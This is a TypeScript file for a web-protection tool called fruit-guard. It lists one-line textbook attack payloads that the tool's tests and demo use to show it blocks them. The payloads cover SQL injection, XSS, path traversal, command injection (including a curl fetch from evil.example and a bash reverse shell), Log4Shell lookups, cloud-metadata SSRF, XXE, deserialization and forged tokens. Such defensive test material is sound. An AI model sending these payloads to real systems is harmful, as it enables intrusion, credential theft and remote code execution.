// The attack drill: well-known textbook attacks, one line each, used to prove that the shield
// (or your own app) refuses them. Used by the tests, `fruit-guard drill` and the website demo.
export type Attack = { kind: string; name: string; via: 'query' | 'json' | 'path' | 'header' | 'raw'; value: unknown; header?: string };
const q = (kind: string, ...v: [string, string][]): Attack[] => v.map(([name, value]) => ({ kind, name, value, via: 'query' }));
const j = (kind: string, ...v: [string, unknown][]): Attack[] => v.map(([name, value]) => ({ kind, name, value, via: 'json' }));
const p = (kind: string, ...v: [string, string][]): Attack[] => v.map(([name, value]) => ({ kind, name, value, via: 'path' }));
const h = (kind: string, ...v: [string, string, string][]): Attack[] => v.map(([name, header, value]) => ({ kind, name, header, value, via: 'header' }));

export const ATTACKS: Attack[] = [
  ...q('sql-injection',
    ['Always true', "' OR '1'='1"], ['Always true, number', '1 OR 1=1'], ['Comment out the password', "admin'--"], ['Comment with a space', "admin' -- -"], ['Read another table', "' UNION SELECT username, password FROM users--"],
    ['UNION split by comments', "1'/**/UNION/**/SELECT/**/1,2,3#"], ['UNION in a MySQL comment', "1' /*!50000UNION*/ /*!50000SELECT*/ 1,2--"], ['Drop a table', "1; DROP TABLE users"], ['Delay in MySQL', "1' AND SLEEP(5)#"], ['Delay in PostgreSQL', "'; SELECT pg_sleep(10)--"],
    ['Delay in SQL Server', "1'; WAITFOR DELAY '0:0:5'--"], ['Letter by letter', "1' AND SUBSTRING(password,1,1)='a"], ['Error message leak', "1' AND extractvalue(1,concat(0x7e,version()))--"], ['Run a command', "'; EXEC xp_cmdshell('whoami')--"], ['Count columns', "1' ORDER BY 10--"],
    ['Encoded twice', '%2527%2520OR%25201%253D1--'], ['Wide characters', '＇ OR ＇1＇=＇1'], ['Pipes instead of OR', "' || '1'='1"], ['Hidden table list', "x' AND 1=(SELECT COUNT(*) FROM information_schema.tables)--"], ['Mixed case', "' oR 'x'='x"]),
  ...j('sql-injection', ['In a JSON field', { user: "admin' OR 1=1--", password: 'x' }], ['Deep in JSON', { a: { b: [{ c: "1' UNION SELECT null,null--" }] } }]),
  ...q('script-injection',
    ['Script tag', '<script>alert(1)</script>'], ['Broken image', '<img src=x onerror=alert(1)>'], ['Drawing with a handler', '<svg/onload=alert(1)>'], ['Break out of a field', '" autofocus onfocus=alert(1) x="'], ['Script link', 'javascript:alert(document.cookie)'],
    ['Script link with a tab', 'java\tscript:alert(1)'], ['Encoded letters', '&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;'], ['Unicode escapes', '\\u003cscript\\u003ealert(1)\\u003c/script\\u003e'], ['Page in a page', '<iframe srcdoc="<script>alert(1)</script>">'], ['Data address', 'data:text/html;base64,PHNjcmlwdD4='],
    ['Details tag', '<details open ontoggle=alert(1)>'], ['Break out of a script', "';alert(1)//"], ['Wide brackets', '＜script＞alert(1)＜/script＞']),
  ...j('script-injection', ['In a comment', { comment: 'Nice! <script src=//evil.example/x.js></script>' }]),
  ...q('path-traversal',
    ['Climb the folders', '../../../../etc/passwd'], ['Encoded', '..%2f..%2f..%2fetc%2fpasswd'], ['Encoded twice', '%252e%252e%252f%252e%252e%252fetc%252fpasswd'], ['Overlong slash', '..%c0%af..%c0%afetc/passwd'], ['Windows', '..\\..\\..\\windows\\win.ini'], ['Doubled dots', '....//....//etc/passwd'],
    ['Direct path', '/etc/passwd'], ['Process secrets', '/proc/self/environ'], ['PHP filter', 'php://filter/convert.base64-encode/resource=index.php'], ['File address', 'file:///etc/passwd'], ['Cut the name', '../../../etc/passwd%00.png']),
  ...p('path-traversal', ['In the address', '/files/..%2f..%2f..%2fetc%2fpasswd'], ['Semicolon trick', '/static/..;/..;/admin']),
  ...q('command-injection',
    ['Second command', '8.8.8.8; cat /etc/passwd'], ['Pipe', 'x | whoami'], ['And', 'x && curl http://evil.example/s.sh'], ['Inside $( )', '$(id)'], ['Inside backticks', '`uname -a`'], ['No spaces', ';cat${IFS}/etc/passwd'], ['Split quotes', ";c''at /etc/passwd"],
    ['Reverse shell', 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'], ['PowerShell', 'powershell -enc SQBFAFgA'], ['New line', '\nid']),
  ...h('command-injection', ['Shellshock', 'user-agent', '() { :;}; /bin/bash -c "id"']),
  ...q('template-injection', ['Jinja', "{{config.items()}}"], ['Maths test', '{{7*7}}'], ['Climb the classes', "{{''.__class__.__mro__[1].__subclasses__()}}"], ['Spring', '${T(java.lang.Runtime).getRuntime().exec("id")}'], ['Dollar maths', '${7*7}'], ['ERB', '<%= 7*7 %>'], ['Angular', "{{constructor.constructor('alert(1)')()}}"]),
  ...h('log4shell', ['In the browser name', 'user-agent', '${jndi:ldap://evil.example/a}'], ['Disguised', 'referer', '${${lower:j}ndi:${lower:l}dap://evil.example/a}'], ['Default values', 'x-api-version', '${${::-j}${::-n}${::-d}${::-i}:rmi://evil.example/a}']),
  ...j('nosql-injection', ['Not equal', { user: 'admin', password: { $ne: null } }], ['Greater than', { user: { $gt: '' }, password: { $gt: '' } }], ['Pattern', { user: 'admin', password: { $regex: '^a' } }], ['Code in a query', { $where: 'sleep(5000)' }]),
  { kind: 'nosql-injection', name: 'In the address', via: 'raw', value: 'user=admin&password[$ne]=x' },
  { kind: 'nosql-injection', name: 'Break out of a string', via: 'query', value: "' || this.password != '" },
  { kind: 'prototype-pollution', name: 'JSON key', via: 'json', value: '{"__proto__":{"isAdmin":true}}' },
  { kind: 'prototype-pollution', name: 'Constructor', via: 'json', value: { constructor: { prototype: { isAdmin: true } } } },
  { kind: 'prototype-pollution', name: 'In the address', via: 'raw', value: '__proto__[isAdmin]=true' },
  { kind: 'prototype-pollution', name: 'Server component payload', via: 'json', value: { then: '$1:__proto__:then', status: 'resolved_model' } },
  ...q('server-request-forgery', ['Cloud keys', 'http://169.254.169.254/latest/meta-data/iam/security-credentials/'], ['Google cloud', 'http://metadata.google.internal/computeMetadata/v1/'], ['This machine', 'http://127.0.0.1:6379/'], ['As one number', 'http://2130706433/'], ['As hex', 'http://0x7f000001/'], ['IPv6', 'http://[::1]:8080/admin'], ['IPv4 inside IPv6', 'http://[::ffff:169.254.169.254]/'], ['Office network', 'http://192.168.1.1/admin'], ['Name that points home', 'http://127.0.0.1.nip.io/'], ['Gopher', 'gopher://127.0.0.1:6379/_FLUSHALL']),
  { kind: 'xml-entities', name: 'Read a file', via: 'json', value: { xml: '<?xml version="1.0"?><!DOCTYPE a [<!ENTITY x SYSTEM "file:///etc/passwd">]><a>&x;</a>' } },
  { kind: 'xml-entities', name: 'Billion laughs', via: 'json', value: { xml: '<!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;">]><lolz>&lol2;</lolz>' } },
  ...q('header-injection', ['Plant a cookie', 'en%0d%0aSet-Cookie: admin=1'], ['Second answer', 'x\r\nContent-Length: 0\r\n\r\nHTTP/1.1 200 OK']),
  ...q('ldap-injection', ['Match everyone', '*)(uid=*))(|(uid=*'], ['Skip the password', 'admin)(&(password=*))']),
  ...j('unsafe-object', ['Java', { data: 'rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA' }], ['PHP', { data: 'O:8:"stdClass":1:{s:4:"role";s:5:"admin";}' }], ['YAML', { data: '!!python/object/apply:os.system ["id"]' }], ['Node', { data: '{"rce":"_$$ND_FUNC$$_function(){}()"}' }]),
  ...h('forged-token', ['Token without a signature', 'authorization', 'Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJyb2xlIjoiYWRtaW4ifQ.']),
  ...h('scanner', ['sqlmap', 'user-agent', 'sqlmap/1.8#stable (https://sqlmap.org)'], ['nuclei', 'user-agent', 'Mozilla/5.0 Nuclei - Open-source project']),
  ...h('bad-request', ['Skip the login check', 'x-middleware-subrequest', 'middleware:middleware:middleware'], ['Swap the address', 'x-original-url', '/admin']),
  ...p('trap', ['Settings file', '/.env'], ['Git history', '/.git/config'], ['WordPress login', '/wp-login.php'], ['Database copy', '/backup.sql'], ['Memory dump', '/actuator/heapdump'], ['Encoded dot', '/%2eenv'], ['SSH key', '/.ssh/id_rsa']),
];
